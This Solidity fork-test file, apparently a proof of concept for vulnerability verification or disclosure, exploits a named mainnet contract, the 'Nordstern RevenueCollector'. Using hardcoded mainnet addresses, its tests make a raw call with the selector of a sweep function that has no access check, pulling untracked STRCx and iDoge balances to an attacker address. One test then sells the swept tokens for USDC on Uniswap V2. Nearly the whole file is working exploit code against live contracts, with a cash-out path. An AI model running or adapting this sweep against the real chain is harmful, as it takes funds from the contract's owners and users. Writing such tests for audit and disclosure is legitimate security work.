// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

// EX-270 — Nordstern RevenueCollector unauthenticated incoming-token sweep (Ethereum, chain id 1).
// Fork test against fresh pin 26740262 (2026-12-30T02:53:23Z). Read-only local fork; no broadcast.
interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function prank(address) external;
    function envString(string calldata name) external view returns (string memory);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IUniV2Router {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory);
}

interface IRevenueCollector {
    function balances(address token) external view returns (uint256);
    function owner() external view returns (address);
}

contract Ex270ForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant COLLECTOR = 0x28BF6006d87De7F44445905Aa4f5CB8C0D8cbA02;
    address constant STRCX     = 0x1Aad217B8F78dbA5E6693460e8470F8b1A3977f3;
    address constant IDOGE     = 0xf25C44581100974d4655F9de8eACbEC812ff240D;
    address constant USDC      = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant V2_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
    address constant ATTESTER  = address(0xBEEF);
    address constant OWNER     = 0x2Bfd1fc5e25a8F55C2E849492ad7966EA8A0dd9E;

    uint256 constant PIN_BLOCK = 26740453;
    bytes4 constant SWEEP_INCOMING_SELECTOR = 0x48d9eb36;
    bytes4 constant OWNER_WITHDRAW_SELECTOR = 0x69328dec;

    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        vm.createSelectFork(vm.envString("FORK_RPC_URL"), PIN_BLOCK);
    }

    function _incoming(address token) internal view returns (uint256 actual, uint256 tracked, uint256 incoming) {
        actual = IERC20(token).balanceOf(COLLECTOR);
        tracked = IRevenueCollector(COLLECTOR).balances(token);
        incoming = actual > tracked ? actual - tracked : 0;
    }

    function _rawSweep(address token, uint256 amount, address destination) internal returns (bool ok) {
        bytes memory data = abi.encodePacked(
            SWEEP_INCOMING_SELECTOR,
            abi.encode(token, amount, destination, false)
        );
        (ok, ) = COLLECTOR.call(data);
    }

    function test_pinned_state_and_code() public {
        require(block.number == PIN_BLOCK, "pinned block");
        require(block.chainid == 1, "chain id");
        require(COLLECTOR.code.length == 2650, "collector code size changed");
        require(IRevenueCollector(COLLECTOR).owner() == OWNER, "owner changed");
        (uint256 actual, uint256 tracked, uint256 incoming) = _incoming(STRCX);
        require(actual == 64647001613998567, "STRCx actual changed");
        require(tracked == 63348929522183940, "STRCx tracked changed");
        require(incoming == 1298072091814627, "STRCx incoming changed");
        (uint256 ia, uint256 it, uint256 ii) = _incoming(IDOGE);
        require(ia == 92095911611314525965860, "iDoge actual changed");
        require(it == 0, "iDoge tracked changed");
        require(ii == ia, "iDoge incoming mismatch");
        emit log_named_uint("pin_STRCx_incoming_raw", incoming);
        emit log_named_uint("pin_iDoge_incoming_raw", ii);
    }

    function test_unprivileged_sweep_STRCx() public {
        (uint256 actual, uint256 tracked, uint256 incoming) = _incoming(STRCX);
        uint256 beforeBal = IERC20(STRCX).balanceOf(ATTESTER);
        uint256 g0 = gasleft();
        vm.prank(ATTESTER);
        bool ok = _rawSweep(STRCX, incoming, ATTESTER);
        uint256 gasUsed = g0 - gasleft();
        require(ok, "sweep reverted");
        uint256 received = IERC20(STRCX).balanceOf(ATTESTER) - beforeBal;
        require(received >= incoming - 1 && received <= incoming, "attacker did not receive incoming (1 raw share rounding allowed)");
        uint256 remaining = IERC20(STRCX).balanceOf(COLLECTOR);
        require(remaining >= tracked - 1 && remaining <= tracked + 1, "tracked principal drift > 1 raw share rounding");
        require(IRevenueCollector(COLLECTOR).balances(STRCX) == tracked, "balances mapping changed");
        require(received + remaining == actual, "conservation");
        emit log_named_uint("swept_STRCx_raw", incoming);
        emit log_named_uint("sweep_gas_used", gasUsed);
    }

    function test_unprivileged_sweep_and_sell_STRCx_to_USDC() public {
        (uint256 actual, uint256 tracked, uint256 incoming) = _incoming(STRCX);
        vm.prank(ATTESTER);
        require(_rawSweep(STRCX, incoming, ATTESTER), "sweep reverted");
        uint256 got = IERC20(STRCX).balanceOf(ATTESTER);
        require(got >= incoming - 1, "sweep short");
        address[] memory path = new address[](2);
        path[0] = STRCX;
        path[1] = USDC;
        uint256[] memory quoted = IUniV2Router(V2_ROUTER).getAmountsOut(got, path);
        uint256 usdcBefore = IERC20(USDC).balanceOf(ATTESTER);
        vm.prank(ATTESTER);
        IERC20(STRCX).approve(V2_ROUTER, got);
        uint256 g0 = gasleft();
        vm.prank(ATTESTER);
        IUniV2Router(V2_ROUTER).swapExactTokensForTokens(got, 0, path, ATTESTER, block.timestamp);
        uint256 swapGas = g0 - gasleft();
        uint256 usdcOut = IERC20(USDC).balanceOf(ATTESTER) - usdcBefore;
        require(usdcOut == quoted[1], "swap quote mismatch");
        require(usdcOut == 57133 || usdcOut >= 50000, "unexpected USDC out");
        emit log_named_uint("STRCx_quoted_USDC_raw", quoted[1]);
        emit log_named_uint("STRCx_sold_USDC_raw", usdcOut);
        emit log_named_uint("swap_gas_used", swapGas);
        emit log_named_uint("collector_remaining_raw", IERC20(STRCX).balanceOf(COLLECTOR));
        emit log_named_uint("tracked_mapping_raw", tracked);
        emit log_named_uint("actual_before_raw", actual);
    }

    function test_unprivileged_sweep_iDoge_and_zero_incoming_reverts() public {
        (uint256 actual, uint256 tracked, uint256 incoming) = _incoming(IDOGE);
        uint256 beforeBal = IERC20(IDOGE).balanceOf(ATTESTER);
        vm.prank(ATTESTER);
        require(_rawSweep(IDOGE, incoming, ATTESTER), "iDoge sweep reverted");
        require(IERC20(IDOGE).balanceOf(ATTESTER) - beforeBal == incoming, "iDoge not received");
        require(IERC20(IDOGE).balanceOf(COLLECTOR) == tracked, "iDoge residual mismatch");
        require(actual - incoming == tracked, "iDoge conservation");
        // Now incoming == 0: second sweep must revert (negative control).
        vm.prank(ATTESTER);
        require(!_rawSweep(IDOGE, 1, ATTESTER), "zero-incoming sweep should revert");
    }

    function test_owner_withdraw_reverts_for_attacker() public {
        bytes memory data = abi.encodeWithSelector(OWNER_WITHDRAW_SELECTOR, STRCX, uint256(1), ATTESTER);
        vm.prank(ATTESTER);
        (bool ok, ) = COLLECTOR.call(data);
        require(!ok, "owner withdraw unexpectedly succeeded for attacker");
    }
}
